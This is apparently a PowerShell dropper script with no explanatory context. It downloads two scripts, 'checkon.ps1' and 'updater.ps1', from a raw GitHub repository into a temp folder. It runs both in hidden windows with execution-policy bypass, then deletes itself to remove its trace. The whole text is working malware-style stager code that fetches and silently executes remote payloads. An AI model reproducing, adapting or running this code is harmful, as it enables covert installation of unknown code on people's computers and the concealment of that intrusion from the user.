$U = 'https://raw.githubusercontent.com/leorik13-booba/static/main'
$A = 'checkon.ps1'
$B = 'updater.ps1'

$d = "$env:TEMP\ws"; New-Item -ItemType Directory -Force $d | Out-Null
iwr "$U/$A" -OutFile "$d\$A" -UseBasicParsing
iwr "$U/$B" -OutFile "$d\$B" -UseBasicParsing
if (-not (Test-Path "$d\$A") -or -not (Test-Path "$d\$B")) { exit }

Start-Process powershell "-nop -ep bypass -w hidden -f `"$d\$A`"" -WindowStyle Hidden -WorkingDirectory $d
Start-Sleep -Seconds 3
Start-Process powershell "-nop -ep bypass -w hidden -f `"$d\$B`"" -WindowStyle Hidden -WorkingDirectory $d

Remove-Item $PSCommandPath -Force
